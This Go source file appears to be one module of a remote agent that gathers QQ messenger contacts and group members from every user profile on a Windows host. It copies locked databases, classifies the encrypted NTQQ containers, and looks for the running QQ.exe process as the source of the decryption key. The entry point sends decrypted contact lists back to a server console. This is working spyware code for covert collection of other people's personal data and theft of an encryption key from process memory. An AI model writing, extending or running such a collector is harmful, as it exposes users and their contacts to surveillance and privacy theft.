//go:build linux || windows || darwin
// +build linux windows darwin

package main

// QQ contact collection.
//
// The Windows client stores its local data under
//
//	%USERPROFILE%\Documents\Tencent Files\<uin>\nt_qq\nt_db\*.db   (NTQQ 9.x)
//	%USERPROFILE%\Documents\Tencent Files\<uin>\Msg3.0.db         (8.x and older)
//
// Both generations are SQLite, and both encrypt with SQLCipher in most
// deployments; the legacy layout is only sometimes plaintext. Instead of
// hard-coding one table name per version, this collector recognises contact
// tables by their COLUMN shape and reports what it could not read, so an
// encrypted or unfamiliar profile shows up as "encrypted/unreadable" rather than
// as an account with no contacts.
//
// Output is JSON Lines in the same envelope the WeChat collector uses, so the
// console parses both the same way:
//
//	=== qq contacts ===
//	{"uin":"12345","nickname":"…","remark":"…","alias":"…","kind":"friend","source":"…"}
//	{"uin":"12345","nickname":"…","kind":"group_member","group":"67890"}
//	# total_contacts=1
//	# probed: <containers>
//	# encrypted: a.db; b.db

import (
	"bytes"
	"database/sql"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"sort"
	"strings"

	_ "modernc.org/sqlite"
)

const (
	// qqMaxDBsPerAccount bounds the files one account contributes: an NTQQ
	// profile keeps hundreds of shards and the address book is in the first few.
	qqMaxDBsPerAccount = 40
	// qqMaxRowsPerTable bounds one table's scan; a contact table is small, and a
	// message shard that happens to match the name pattern must not stall the task.
	qqMaxRowsPerTable = 5000
	// qqMaxProfileRows bounds a profile cache scan (profile_info_v6 holds every
	// peer ever seen, not just friends). It feeds enrichment only.
	qqMaxProfileRows = 20000
	// qqMaxGroupMemberRows bounds the active-member scan of one group_member
	// table. An account in many large groups can exceed this; the output budget
	// in the decrypted export still caps what is sent to the server.
	qqMaxGroupMemberRows = 20000
	// qqContactOutputBudget leaves headroom under the server's 1 MiB task-result
	// limit so the diagnostics (decrypt counts, totals) are never cut off.
	qqContactOutputBudget = 900 * 1024
)

// qqContact is one address-book entry.
type qqContact struct {
	UIN      string `json:"uin"`
	Nickname string `json:"nickname"`
	Remark   string `json:"remark,omitempty"`
	Alias    string `json:"alias,omitempty"`
	Kind     string `json:"kind"`             // friend | group | group_member | other
	Source   string `json:"source,omitempty"` // database/table the row came from
	Group    string `json:"group,omitempty"`  // owning group code for group_member rows
	Admin    string `json:"admin,omitempty"`  // admin flag for group_member rows
}

// qqContainers lists candidate "Tencent Files" roots: the current profile's
// Documents, the OneDrive-synced variant, the roaming client directory, and every
// local profile (the agent often runs as SYSTEM, whose %USERPROFILE% is the wrong
// one).
func qqContainers() []string {
	var out []string
	seen := make(map[string]struct{})
	add := func(p string) {
		if p == "" {
			return
		}
		key := strings.ToLower(filepath.Clean(p))
		if _, dup := seen[key]; dup {
			return
		}
		seen[key] = struct{}{}
		out = append(out, p)
	}
	if home := os.Getenv("USERPROFILE"); home != "" {
		add(filepath.Join(home, "Documents", "Tencent Files"))
		add(filepath.Join(home, "OneDrive", "Documents", "Tencent Files"))
	}
	if appdata := os.Getenv("APPDATA"); appdata != "" {
		add(filepath.Join(appdata, "Tencent", "QQ"))
	}
	drive := os.Getenv("SystemDrive")
	if drive == "" {
		drive = `C:`
	}
	users := filepath.Join(drive+`\`, "Users")
	if entries, err := os.ReadDir(users); err == nil {
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			name := e.Name()
			if strings.HasPrefix(name, "Default") || name == "Public" || name == "All Users" {
				continue
			}
			home := filepath.Join(users, name)
			add(filepath.Join(home, "Documents", "Tencent Files"))
			add(filepath.Join(home, "OneDrive", "Documents", "Tencent Files"))
		}
	}
	return out
}

// qqAccountDBs collects the candidate databases of every QQ account under the
// given containers, newest-generation layout first.
func qqAccountDBs(containers []string) []string {
	var files []string
	seen := make(map[string]struct{})
	// One file can be reachable through several container paths: with OneDrive's
	// Known Folder Move, Documents and OneDrive\Documents are the same directory, so
	// a path-level dedupe listed every database twice and the console reported
	// "42 databases" for 21 files.
	add := func(path string) {
		key := strings.ToLower(filepath.Clean(path))
		if resolved, err := filepath.EvalSymlinks(path); err == nil {
			key = strings.ToLower(filepath.Clean(resolved))
		}
		if _, dup := seen[key]; dup {
			return
		}
		seen[key] = struct{}{}
		files = append(files, path)
	}
	for _, container := range containers {
		entries, err := os.ReadDir(container)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			// Account directories are the user's QQ number.
			if !isDigits(e.Name()) {
				continue
			}
			account := filepath.Join(container, e.Name())
			collected := 0
			// NTQQ: nt_qq/nt_db/*.db (profile, group and message shards).
			ntDB := filepath.Join(account, "nt_qq", "nt_db")
			if st, statErr := os.Stat(ntDB); statErr == nil && st.IsDir() {
				_ = filepath.WalkDir(ntDB, func(path string, d fs.DirEntry, walkErr error) error {
					if walkErr != nil || collected >= qqMaxDBsPerAccount {
						return nil
					}
					if d.IsDir() || !strings.HasSuffix(strings.ToLower(d.Name()), ".db") {
						return nil
					}
					add(path)
					collected++
					return nil
				})
			}
			// Legacy: the databases sit directly in the account directory.
			if entries, err := os.ReadDir(account); err == nil {
				for _, f := range entries {
					if f.IsDir() || !strings.HasSuffix(strings.ToLower(f.Name()), ".db") {
						continue
					}
					add(filepath.Join(account, f.Name()))
				}
			}
		}
	}
	sort.Strings(files)
	return files
}

// qqContactTableName reports whether a table name looks like an address book, and
// which kind its rows are.
func qqContactTableName(table string) (string, bool) {
	lower := strings.ToLower(table)
	switch {
	case strings.Contains(lower, "group"):
		// Group lists and group member tables; "groupmsg" style shards are
		// excluded because they carry messages, not members.
		if strings.Contains(lower, "msg") || strings.Contains(lower, "message") {
			return "", false
		}
		return "group", true
	case strings.Contains(lower, "buddy"), strings.Contains(lower, "friend"),
		strings.Contains(lower, "contact"), strings.Contains(lower, "profile"):
		if strings.Contains(lower, "msg") || strings.Contains(lower, "message") {
			return "", false
		}
		return "friend", true
	}
	return "", false
}

// qqPickColumn returns the first column present out of the candidates. Column
// names are matched case-insensitively because the two client generations spell
// them differently.
func qqPickColumn(cols map[string]string, candidates ...string) string {
	for _, want := range candidates {
		if actual, ok := cols[want]; ok {
			return actual
		}
	}
	return ""
}

// qqTableContacts reads one table as contacts. It returns nil when the table has
// no QQ-number column — an address-book-shaped name alone is not enough.
func qqTableContacts(db *sql.DB, table, kind, source string) []qqContact {
	cols, err := qqTableColumns(db, table)
	if err != nil {
		return nil
	}
	// The QQ number column is spelled differently per table: `uin` for friends,
	// `groupCode`/`group_id` for groups, `uid`/`tinyid` on newer NTQQ schemas.
	uin := qqPickColumn(cols, "uin", "uin_str", "frienduin", "buddyuin", "guin", "qq", "qqnumber", "qq_number",
		"groupcode", "group_code", "groupid", "group_id", "groupuin", "uid", "tinyid")
	if uin == "" {
		return nil
	}
	nick := qqPickColumn(cols, "nick", "nickname", "nick_name", "name", "groupname", "group_name", "remark_name")
	remark := qqPickColumn(cols, "remark", "remarks", "remark_name", "memo")
	alias := qqPickColumn(cols, "alias", "alias_name", "pinyin")

	expr := func(name string) string {
		if name == "" {
			return "''"
		}
		return `IFNULL(CAST("` + name + `" AS TEXT),'')`
	}
	// #nosec G201 -- table and column names come from this database's own schema
	// (PRAGMA table_info), never request input, and every one is double-quoted by
	// quoteSQLiteIdent.
	query := fmt.Sprintf(`SELECT %s, %s, %s, %s FROM %s LIMIT %d`,
		expr(uin), expr(nick), expr(remark), expr(alias), quoteSQLiteIdent(table), qqMaxRowsPerTable)

	rows, err := db.Query(query)
	if err != nil {
		return nil
	}
	defer rows.Close()

	var out []qqContact
	for rows.Next() {
		var raw, nickVal, remarkVal, aliasVal string
		if rows.Scan(&raw, &nickVal, &remarkVal, &aliasVal) != nil {
			continue
		}
		number := strings.TrimSpace(raw)
		// A QQ number (or group code) is numeric; anything else is a local rowid
		// or an internal id that would only add noise to the address book.
		if number == "" || !isDigits(number) {
			continue
		}
		out = append(out, qqContact{
			UIN:      number,
			Nickname: strings.TrimSpace(nickVal),
			Remark:   strings.TrimSpace(remarkVal),
			Alias:    strings.TrimSpace(aliasVal),
			Kind:     kind,
			Source:   source,
		})
	}
	return out
}

// qqTableColumns maps lower-cased column names to their real spelling.
func qqTableColumns(db *sql.DB, table string) (map[string]string, error) {
	rows, err := db.Query("PRAGMA table_info(" + quoteSQLiteIdent(table) + ")")
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	cols := make(map[string]string)
	for rows.Next() {
		var cid int
		var name, ctype string
		var notNull, pk int
		var dflt sql.NullString
		if rows.Scan(&cid, &name, &ctype, &notNull, &dflt, &pk) != nil {
			continue
		}
		cols[strings.ToLower(name)] = name
	}
	return cols, rows.Err()
}

// quoteSQLiteIdent wraps an identifier in double quotes, doubling any quote it
// already contains, so a table name from PRAGMA cannot break out of the statement.
func quoteSQLiteIdent(name string) string {
	return `"` + strings.ReplaceAll(name, `"`, `""`) + `"`
}

// qqTableNames lists the candidate contact tables of one database.
func qqTableNames(db *sql.DB) []string {
	rows, err := db.Query("SELECT name FROM sqlite_master WHERE type='table'")
	if err != nil {
		return nil
	}
	defer rows.Close()
	var out []string
	for rows.Next() {
		var name string
		if rows.Scan(&name) == nil && name != "" {
			out = append(out, name)
		}
	}
	return out
}

// qqOpenDB opens one QQ database for reading. The live client keeps its files open
// and locked in some builds, so a read-only open is tried first and a temp copy is
// used when the driver cannot open the original; the returned cleanup closes the
// handle and removes the copy.
//
// This is deliberately not shared with the WeChat collector: that file belongs to
// the same optional module but a build that keeps one and drops the other must
// still compile.
func qqOpenDB(path string) (*sql.DB, func(), error) {
	dsn := "file:" + strings.ReplaceAll(filepath.ToSlash(path), "?", "%3f") + "?mode=ro"
	if db, err := sql.Open("sqlite", dsn); err == nil {
		if pingErr := db.Ping(); pingErr == nil {
			return db, func() { _ = db.Close() }, nil
		}
		_ = db.Close()
	}
	tmp, err := os.CreateTemp("", "qq-contacts-*.db")
	if err != nil {
		return nil, func() {}, err
	}
	tmpPath := tmp.Name()
	_ = tmp.Close()
	if err := copyFileInto(tmpPath, path); err != nil {
		_ = os.Remove(tmpPath)
		return nil, func() {}, err
	}
	db, err := sql.Open("sqlite", "file:"+filepath.ToSlash(tmpPath)+"?mode=ro")
	if err != nil {
		_ = os.Remove(tmpPath)
		return nil, func() {}, err
	}
	return db, func() {
		_ = db.Close()
		_ = os.Remove(tmpPath)
	}, nil
}

// copyFileInto copies src to dst (which already exists) byte for byte.
func copyFileInto(dst, src string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_WRONLY|os.O_TRUNC, 0o600)
	if err != nil {
		return err
	}
	if _, err := io.Copy(out, in); err != nil {
		_ = out.Close()
		return err
	}
	return out.Close()
}

// qqReadDBContacts reads every contact-shaped table of one database.
func qqReadDBContacts(dbPath string) []qqContact {
	db, cleanup, err := qqOpenDB(dbPath)
	if err != nil {
		return nil
	}
	defer cleanup()
	base := filepath.Base(dbPath)
	var out []qqContact
	for _, table := range qqTableNames(db) {
		kind, ok := qqContactTableName(table)
		if !ok {
			continue
		}
		rows := qqTableContacts(db, table, kind, base+"/"+table)
		if len(rows) == 0 {
			// NTQQ tables spell their columns as numeric field ids (1002 uin,
			// 20002 nickname, 20009 remark, 60001 group code); the legacy
			// by-name reader finds no uin column there.
			if cols, colErr := qqTableColumns(db, table); colErr == nil {
				if numeric, ok := qqNumericTableContacts(db, table, cols, base, qqMaxRowsPerTable); ok {
					rows = numeric
				}
			}
		}
		out = append(out, rows...)
	}
	return out
}

// qqIsPlainSQLite checks the 16-byte SQLite magic.
func qqIsPlainSQLite(path string) bool {
	kind, _, _ := qqContainerInfo(path)
	return kind == qqContainerPlain
}

// QQ database container kinds.
const (
	qqContainerPlain = "sqlite" // readable SQLite
	qqContainerNTQQ  = "ntqq"   // the QQ client's own encrypted container
	qqContainerOther = "other"  // neither (empty, unrelated, unreadable)
)

// qqContainerInfo classifies one database file and, for the NTQQ container, reads
// the parameters its header publishes in clear.
//
// NTQQ (QQ 9.x) does not write a plain SQLite header: it writes its own 512-byte
// prologue ("SQLite header 3\0" as a decoy, the "QQ_NT DB" marker, a 32-byte
// per-database value, then the container version and the HMAC algorithm as short
// length-prefixed fields) and encrypts the rest of every 4096-byte page. That is why
// the flat "is this a SQLite file" check classified all 21 databases as merely
// "encrypted" and the operator learned nothing: the file says exactly what it is.
func qqContainerInfo(path string) (kind, version, hmac string) {
	f, err := os.Open(path)
	if err != nil {
		return qqContainerOther, "", ""
	}
	defer f.Close()
	head := make([]byte, 512)
	n, _ := io.ReadFull(f, head)
	if n < 16 {
		return qqContainerOther, "", ""
	}
	head = head[:n]
	if string(head[:16]) == "SQLite format 3\x00" {
		return qqContainerPlain, "", ""
	}
	if string(head[:16]) != "SQLite header 3\x00" {
		return qqContainerOther, "", ""
	}
	// The marker sits at offset 32, but scan the prologue instead of trusting one
	// offset: a future container revision may move it.
	if !bytes.Contains(head, []byte("QQ_NT DB")) {
		return qqContainerOther, "", ""
	}
	for _, candidate := range []string{"HMAC_SHA1", "HMAC_SHA256", "HMAC_SHA512"} {
		if bytes.Contains(head, []byte(candidate)) {
			hmac = candidate
			break
		}
	}
	version = qqProbeVersion(head)
	return qqContainerNTQQ, version, hmac
}

// qqProbeVersion pulls the "1.1.0.1"-shaped version string out of the NTQQ prologue.
func qqProbeVersion(head []byte) string {
	for i := 0; i+7 <= len(head); i++ {
		segment := head[i:]
		end := 0
		for end < len(segment) && end < 16 {
			b := segment[end]
			if (b >= '0' && b <= '9') || b == '.' {
				end++
				continue
			}
			break
		}
		candidate := string(segment[:end])
		if strings.Count(candidate, ".") == 3 && !strings.HasSuffix(candidate, ".") && !strings.HasPrefix(candidate, ".") {
			return candidate
		}
	}
	return ""
}

// isDigits reports whether s is a non-empty run of ASCII digits.
func isDigits(s string) bool {
	if s == "" {
		return false
	}
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return true
}

// exportQQContactsFrom is the same collector over an explicit container list, so the
// envelope (and in particular what it says about an encrypted container) is
// testable without touching the host's real QQ directories.
func exportQQContactsFrom(containers []string) string {
	var sb strings.Builder
	sb.WriteString("=== qq contacts ===\n")
	files := qqAccountDBs(containers)
	if len(files) == 0 {
		sb.WriteString("(QQ contact data not found or not on Windows)\n")
		if len(containers) > 0 {
			fmt.Fprintf(&sb, "# probed: %s\n", strings.Join(containers, "; "))
		}
		return sb.String()
	}

	var readable, encrypted []string
	var ntqqVersion, ntqqHMAC string
	ntqqCount := 0
	for _, path := range files {
		kind, version, hmac := qqContainerInfo(path)
		if kind == qqContainerPlain {
			readable = append(readable, path)
			continue
		}
		if kind == qqContainerNTQQ {
			// Worth saying out loud: these are not "some encrypted files", they are
			// the QQ client's own container and the header names its parameters.
			ntqqCount++
			if ntqqVersion == "" && version != "" {
				ntqqVersion = version
			}
			if ntqqHMAC == "" && hmac != "" {
				ntqqHMAC = hmac
			}
		}
		encrypted = append(encrypted, path)
	}

	seen := make(map[string]struct{})
	total := 0
	for _, path := range readable {
		for _, c := range qqReadDBContacts(path) {
			if _, dup := seen[c.UIN]; dup {
				continue
			}
			seen[c.UIN] = struct{}{}
			line, err := json.Marshal(c)
			if err != nil {
				continue
			}
			sb.WriteString(string(line))
			sb.WriteString("\n")
			total++
		}
	}
	if total == 0 {
		sb.WriteString("(no readable contacts found)\n")
	}
	fmt.Fprintf(&sb, "# total_contacts=%d\n", total)
	if len(containers) > 0 {
		fmt.Fprintf(&sb, "# probed: %s\n", strings.Join(containers, "; "))
	}
	if len(encrypted) > 0 {
		names := make([]string, 0, len(encrypted))
		for _, p := range encrypted {
			names = append(names, filepath.Base(p))
		}
		fmt.Fprintf(&sb, "# encrypted: %s\n", strings.Join(names, "; "))
	}
	if ntqqCount > 0 {
		// The parameters are read from the container's own prologue, so the console
		// can show what these databases are instead of a bare "encrypted".
		detail := fmt.Sprintf("# ntqq: %d database(s) in the QQ_NT container", ntqqCount)
		if ntqqVersion != "" {
			detail += " v" + ntqqVersion
		}
		if ntqqHMAC != "" {
			detail += " (" + ntqqHMAC + ")"
		}
		sb.WriteString(detail + "\n")
		// The key that opens them exists only inside the signed-in client process.
		if pid, running := qqClientRunning(); running {
			fmt.Fprintf(&sb, "# key_source: QQ.exe is running (pid %d); NTQQ keeps the database key inside that process\n", pid)
		} else {
			sb.WriteString("# key_source: QQ.exe is not running — the container key only exists inside the signed-in client, so sign in and collect again\n")
		}
	}
	return sb.String()
}

// handleQQContacts is the qq_contacts task entry point.
func handleQQContacts(task Task, res *TaskResult) {
	containers := qqContainers()
	files := qqAccountDBs(containers)
	encrypted := false
	for _, path := range files {
		if kind, _, _ := qqContainerInfo(path); kind != qqContainerPlain {
			encrypted = true
			break
		}
	}
	if encrypted {
		// NTQQ (QQ 9.x) encrypts its databases. Decrypt them with the passphrase
		// recovered from the signed-in QQ process and export the contact rows
		// (QQ number, nickname, remark, QID, group name). If the client is not
		// running the report names that instead of showing an empty address book.
		res.Output = exportQQContactsDecrypted(containers)
	} else {
		res.Output = exportQQContactsFrom(containers)
	}
}
